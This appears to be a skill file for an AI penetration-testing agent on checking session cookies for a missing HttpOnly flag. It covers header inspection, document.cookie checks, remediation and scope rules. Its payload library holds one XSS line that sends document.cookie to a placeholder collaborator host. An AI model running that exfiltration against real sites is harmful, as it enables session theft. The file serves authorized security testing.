---
skill: missing-httponly-flag
name: Missing HttpOnly Flag Testing
version: 1.0.0
category: session
severity: high
owasp: [A07:2021]
cwe: [CWE-1004, CWE-79]
tags: [vapt, session, cookie, httponly, xss]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap]
inputs: [target, session_cookie_names]
outputs: [findings.json, poc/, evidence/]
---

# Missing HttpOnly Flag

## Purpose
Detect session/auth cookies without `HttpOnly` — making them
JS-readable and exploitable via XSS (`document.cookie`) or other
client-side injection.

## When to Use
- Any session cookie.
- Any auth cookie.
- Any cookie containing sensitive data.
- Any cookie used for CSRF / remember-me / preferences with security
  impact.

## Preconditions & Signals
- `Set-Cookie` header without `HttpOnly`.
- Cookie visible in `document.cookie`.
- XSS exists (cross-ref `10`/`11`/`12`).

## Agent Workflow
1. **Capture login response** — `Set-Cookie` headers.
2. **Inspect flags** — `HttpOnly` present? If absent → finding.
3. **Enumerate all cookies** — session, auth, CSRF, remember-me.
4. **Check `document.cookie`** — via browser (Playwright) or JS
   console:
   ```javascript
   document.cookie
   ```
   If session cookie appears → missing `HttpOnly`.
5. **Chain with XSS** — if XSS exists (see XSS skills), demonstrate
   `document.cookie` exfil.
6. **Assess impact** — cookie value length, session lifetime, scope
   (domain/path), sensitive data in cookie.
7. **Confirm** — `document.cookie` returns session cookie.
8. **Evidence** — `Set-Cookie` header, `document.cookie` dump, XSS
   chain (if applicable).

## Payload Library

**Set-Cookie inspection**
```http
Set-Cookie: session=<value>; Path=/; Secure; SameSite=Lax
```
(No `HttpOnly` → finding.)

**Expected good**
```http
Set-Cookie: session=<value>; Path=/; HttpOnly; Secure; SameSite=Strict
```

**document.cookie check**
```javascript
// In browser console on authenticated page
document.cookie
// If session=<value> appears -> missing HttpOnly

// If empty or only non-session cookies -> HttpOnly present
```

**Playwright check**
```javascript
const cookies = await page.evaluate(() => document.cookie);
console.log(cookies);
// Compare to Set-Cookie from login
```

**XSS exfil chain (if XSS exists)**
```javascript
fetch('https://COLLAB/?c=' + btoa(document.cookie));
```

**Cookie scope check**
```
Domain=.target.example  -> cookie readable on all subdomains
Path=/                  -> cookie readable on all paths
```

**Cookie lifetime check**
```
Max-Age=86400           -> readable for 24h
Max-Age=31536000        -> readable for 1 year
```

**Cookie content check**
```
If cookie contains sensitive data (session ID, user data, PII, API key)
-> missing HttpOnly is high impact
```

**Multiple cookies check**
```
List all cookies from document.cookie:
  session=...         -> missing HttpOnly (session)
  csrf_token=...      -> missing HttpOnly (CSRF)
  theme=dark          -> missing HttpOnly (preference — not a bug)
  analytics_id=...    -> missing HttpOnly (analytics — usually fine)
```

**Subdomain cookie check**
```
Cookies set on subdomain (e.g., app.target.example):
  - Subdomain can read its own cookies
  - If XSS on subdomain -> session readable
```

**Third-party cookie check**
```
Cookies set on third-party domain (analytics, CDN):
  - Not affected by HttpOnly
  - But their absence in document.cookie doesn't matter
```

**Cookie in URL (not applicable)**
```
URL rewriting (:jsessionid=) -> HttpOnly doesn't apply
-> cross-ref 63-session-token-leakage
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| `Set-Cookie` lacks `HttpOnly` | Finding |
| `document.cookie` returns session cookie | Confirmed |
| `document.cookie` omits session cookie | HttpOnly present |
| XSS exists + cookie readable | Critical chain |
| Cookie is preference (not session) | Low / informational |

## False Positives
- Cookie is non-sensitive (theme, language).
- Cookie is read by client-side JS legitimately (e.g., CSRF token
  used by JS).
- `document.cookie` empty due to browser settings.
- Cookie in URL (HttpOnly doesn't apply).
- WAF blocks.

## Burp MCP Hooks
- `get_proxy_history` to capture all `Set-Cookie` headers.
- `send_http1_request` to re-capture login response.
- `set_active_editor_contents` for Repeater.
- Note: `document.cookie` requires browser execution — use Playwright
  or Browser MCP if available. Burp alone cannot read JS-accessible
  cookies; rely on `Set-Cookie` header inspection.

## Reporting
Cookie name, missing `HttpOnly`, evidence (`Set-Cookie` header,
`document.cookie` dump), sensitive content, XSS chain if applicable,
impact (session theft via XSS), CVSS.

## Remediation
- `HttpOnly` on all session/auth cookies.
- `HttpOnly` on remember-me / long-lived cookies.
- `HttpOnly` on CSRF cookies (unless JS explicitly needs to read them
  — use separate CSRF token in header if needed).
- `__Host-` prefix (implies `Secure`, `Path=/`, no `Domain`).
- Avoid storing sensitive data in cookies (only opaque session ID).
- CSP + XSS prevention to reduce exfil risk.

## Safety & Rules
- Authorized scope only.
- Use test accounts.
- Do not exfiltrate real cookies.
- Use canary XSS payloads if chaining.
- Stop at proof.
- Log every request.

## References
- OWASP ASVS V3.4.2
- CWE-1004 / CWE-79
- OWASP: "HttpOnly"
- MDN: "HttpOnly"